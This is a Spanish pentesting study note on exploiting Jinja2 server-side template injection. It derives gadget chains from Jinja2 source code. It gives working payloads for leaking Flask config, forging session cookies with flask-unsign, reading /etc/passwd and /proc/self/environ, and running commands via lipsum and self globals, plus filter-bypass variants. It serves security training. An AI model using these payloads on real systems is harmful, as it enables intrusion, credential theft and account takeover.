---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Server-Side/SSTI
Descripción: "De dónde sale cada gadget de Jinja2 leyendo su código fuente: por qué el payload de libro es largo, por qué lipsum es corto y cómo derivar uno nuevo"
Fecha de actualización: 2026-12-27
Nota previa: "[[01 - Identificación de SSTI]]"
Nota siguiente: "[[03 - Explotación de SSTI - Twig]]"
Area: "[[SSTI.base|SSTI]]"
---

Confirmado que el motor es **Jinja2** (el de `Flask`, opcional en `Django` —que trae además su motor nativo, mucho más restringido y sin esta cadena—), la explotación escala de fuga de información a RCE. La idea central: <mark style="background: #ADCCFFA6;">desde el contexto de la plantilla se navegan los **atributos de los objetos Python** hasta alcanzar una función peligrosa</mark>. Lo que casi nadie explica es de dónde sale cada eslabón, y sin eso solo puedes copiar payloads: no puedes fabricar uno cuando el filtro te bloquea el que te sabías.

> [!example]+ Caso real — Uber Flask/Jinja2 SSTI · $10.000 · [H1 #125980](https://hackerone.com/reports/125980)
> Orange Tsai puso `{{1+1}}` como nombre de perfil en `riders.uber.com` (Node/Express) y recibió un email de notificación con un literal **"2"**: la entrada había cruzado a un servicio distinto, en Flask/Jinja2 (`vault.uber.com`). Confirmó la ejecución con `{% for c in [1,2,3] %}{{c,c,c}}{% endfor %}` renderizado en el email y **paró ahí**, sin forzar el RCE. **Lección**: rastrea qué stack expone cada subdominio y prueba si un input en *un* servicio acaba renderizándose en **otro** — el canal de salida (email, PDF, factura) es a menudo el que tiene el motor.

# Fuga de información: `config` antes que nada

En Flask, `config` está en el contexto de toda plantilla y lleva la configuración entera:

```jinja2
{{ config.items() }}
```

<mark style="background: #FF5582A6;">La `SECRET_KEY` es el premio</mark>, y es independiente del RCE. Las sesiones de Flask van **firmadas, no cifradas**: con la clave puedes forjar la cookie de cualquier usuario sin ejecutar un solo proceso en el servidor.

```shell-session
$ flask-unsign --decode --cookie 'eyJ1c2VyIjoiYm9iIn0...'
$ flask-unsign --sign --cookie "{'user':'admin','admin':True}" --secret 'la-clave-filtrada'
```

> [!tip]+ Por qué esto importa para el informe
> Un ATO demostrado con una cookie forjada es **ruidoso cero**: no crea procesos, no toca el disco, no dispara EDR. Si el alcance del engagement prohíbe ejecutar comandos, esta es la vía para demostrar impacto crítico sin salirte. `flask-unsign` v1.2.1 (último push 2024-12-03, 671 ★) sigue siendo la herramienta de referencia.

# De dónde salen los gadgets: leer `jinja2/`

Aquí está la diferencia entre memorizar y entender. Jinja2 no expone `os` ni `open`, pero sí expone objetos, y cada objeto arrastra el **módulo donde fue definido**. La regla es una sola:

> `funcion.__globals__` (o `Clase.__init__.__globals__`) **es el diccionario de globales del fichero `.py` donde vive ese objeto** — con todo lo que ese fichero importó.

Así que la pregunta operativa no es «¿qué payload me sé?», sino **«¿qué objetos tengo a mano y qué importa su fichero?»**. En Jinja2 la respuesta está en `src/jinja2/defaults.py`:

```python
DEFAULT_NAMESPACE = {
    "range": range,
    "dict": dict,
    "lipsum": generate_lorem_ipsum,
    "cycler": Cycler,
    "joiner": Joiner,
    "namespace": Namespace,
}
```

<mark style="background: #8000E1A6;">Esos seis nombres están en **toda** plantilla de Jinja2, con Flask o sin él</mark>. Y cuatro de ellos —`lipsum`, `cycler`, `joiner`, `namespace`— están definidos en `src/jinja2/utils.py`, cuya **línea 3 es `import os`**.

De ahí sale, derivado y no memorizado, el gadget corto:

```jinja2
{{ lipsum.__globals__.os.popen('id').read() }}
```

Dos saltos: `lipsum` → su módulo → `os`. Sin `__builtins__`, sin `__import__`, sin `__init__`.

| Objeto | Qué es | Cómo se accede a sus globales |
| - | - | - |
| `lipsum` | **función** `generate_lorem_ipsum` | `lipsum.__globals__` — directo |
| `cycler` · `joiner` · `namespace` | **clases** | `cycler.__init__.__globals__` — hay que pasar por un método |
| `range` · `dict` | tipos *built-in* de C | **no funcionan**: su `__init__` es un *slot wrapper*, sin `__globals__` |

<mark style="background: #FFB8EBA6;">Esa distinción función-vs-clase es la que las *cheat sheets* mezclan</mark> y por la que mucha gente cree que `{{ cycler.__globals__ }}` falla "por el filtro" cuando falla porque una clase no tiene `__globals__`.

## Por qué el payload de libro es tan largo

El payload clásico es este, y ahora se entiende su forma:

```jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

`self` es un `TemplateReference` —el código de `jinja2/runtime.py` lo dice literalmente: `class TemplateReference:` / `"""The `self` in templates."""`—. Luego `self.__init__.__globals__` son las globales de **`runtime.py`**, y <mark style="background: #FFB8EBA6;">`runtime.py` **no** importa `os`</mark>: importa `functools`, `sys`, `typing`, `collections.abc` e `itertools`. Por eso hace falta el rodeo por `__builtins__.__import__('os')`: desde ahí `os` no está, hay que traerlo.

Y de ese mismo dato sale una variante que casi nadie usa, porque `runtime.py` **sí** importa `sys`:

```jinja2
{{ self.__init__.__globals__.sys.modules.os.popen('id').read() }}
```

Funciona siempre que algo del proceso haya importado `os` —en una app Flask real, siempre—, y <mark style="background: #FFB86CA6;">esquiva cualquier filtro que bloquee `__builtins__` o `__import__`</mark> sin tocar ninguna de las dos palabras.

# Lectura de ficheros

Con `open` (que vive en `__builtins__`, no se puede llamar directa) o por la vía corta:

```jinja2
{{ lipsum.__globals__.__builtins__.open("/etc/passwd").read() }}
{{ self.__init__.__globals__.__builtins__.open("/proc/self/environ").read() }}
```

<mark style="background: #FFB86CA6;">`/proc/self/environ` suele rendir más que `/etc/passwd`</mark>: trae las variables de entorno del proceso, que en un despliegue moderno es donde están `DATABASE_URL`, `SECRET_KEY` y los tokens de cloud. Y `/proc/self/cmdline` dice con qué se arrancó el servicio.

Leer el código fuente de la app desde aquí revela rutas, credenciales y otros fallos, igual de valioso que en [[01 - Local File Inclusion (LFI)|LFI clásica]].

# Ejecución de comandos

```jinja2
{{ lipsum.__globals__.os.popen('id').read() }}
```

<mark style="background: #ADCCFFA6;">`popen(...).read()` ejecuta **y devuelve la salida**; `os.system(...)` devuelve solo el código de salida</mark>, así que a ciegas no te sirve de nada — es el fallo que más veces hace creer que «el RCE no funciona». <mark style="background: #8000E1A6;">Esto es RCE como el usuario del servicio web</mark> — el punto de partida para una reverse shell y la escalada (ver [[01 - Explotación básica - web shells y reverse shells|reverse shells]]).

> [!warning]+ Antes de lanzar el comando, piensa en la telemetría
> `{{7*7}}` es invisible para un EDR —solo hay aritmética dentro del intérprete—, pero `popen('id')` crea un **proceso hijo del servidor web**, que es exactamente el patrón que cazan `auditd`, Falco y Sysmon. El salto de capa es el momento en que pasas de indetectable a ruidoso, y conviene cruzarlo una sola vez y con el comando que de verdad necesitas. El detalle, en [[09 - Detección y telemetría de SSTI|la nota 09]].

## Variantes por si el contexto no es Flask

- `{{ request.application.__globals__.__builtins__ }}` — **solo Flask**: `request` no existe en Jinja2 a secas.
- `{{ ''.__class__.__mro__[1].__subclasses__() }}` — la vía universal de Python: sube a `object` y lista todas sus subclases para buscar una que envuelva `subprocess.Popen`. Es larga, frágil (el índice cambia entre versiones) y llena de guiones bajos; se usa cuando los globales están cortados.
- `{{ cycler.__init__.__globals__.os.popen('id').read() }}` — el relevo natural si `lipsum` está en lista negra.

> [!info]+ Versiones y verificación
> Comprobado contra el código de `pallets/jinja` rama `main` el 2026-12-27; Jinja2 publicado en PyPI: **3.1.6**. Para confirmar la versión desde la propia plantilla: `{{ lipsum.__globals__['__name__'] }}` devuelve `jinja2.utils`, y `{{ cycler.__init__.__globals__.__loader__ }}` revela la ruta del paquete en disco.

# Qué llevarse

La cadena no se memoriza: se deriva. Tienes un objeto → mira en qué fichero de la librería vive → mira qué importa ese fichero → esa es tu superficie. Es el mismo razonamiento que sirve para cualquier motor con introspección (Mako, ERB) y el que te saca del atasco cuando el filtro bloquea justo el payload que llevabas apuntado. Los bypasses de filtro y de `SandboxedEnvironment` son el paso siguiente: [[04 - Evasión de filtros y sandbox en SSTI|evasión]].

> [!info]+ Fuentes
> - Código verificado el 2026-12-27: [`pallets/jinja` — `src/jinja2/defaults.py`](https://github.com/pallets/jinja/blob/main/src/jinja2/defaults.py) (`DEFAULT_NAMESPACE`) · [`src/jinja2/utils.py`](https://github.com/pallets/jinja/blob/main/src/jinja2/utils.py) (`import os` en la línea 3; `generate_lorem_ipsum`, `Cycler`, `Joiner`, `Namespace`) · [`src/jinja2/runtime.py`](https://github.com/pallets/jinja/blob/main/src/jinja2/runtime.py) (`class TemplateReference`, sin `os`)
> - [PortSwigger — Exploiting SSTI](https://portswigger.net/web-security/server-side-template-injection/exploiting) · [Flask — Sessions y `SECRET_KEY`](https://flask.palletsprojects.com/en/stable/api/#sessions) · [`Paradoxis/Flask-Unsign`](https://github.com/Paradoxis/Flask-Unsign) · [PayloadsAllTheThings — SSTI (Jinja2)](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md#jinja2)

El mismo recorrido —fuga → lectura → RCE— en el otro motor mayoritario, esta vez ejecutando PHP: [[03 - Explotación de SSTI - Twig]].
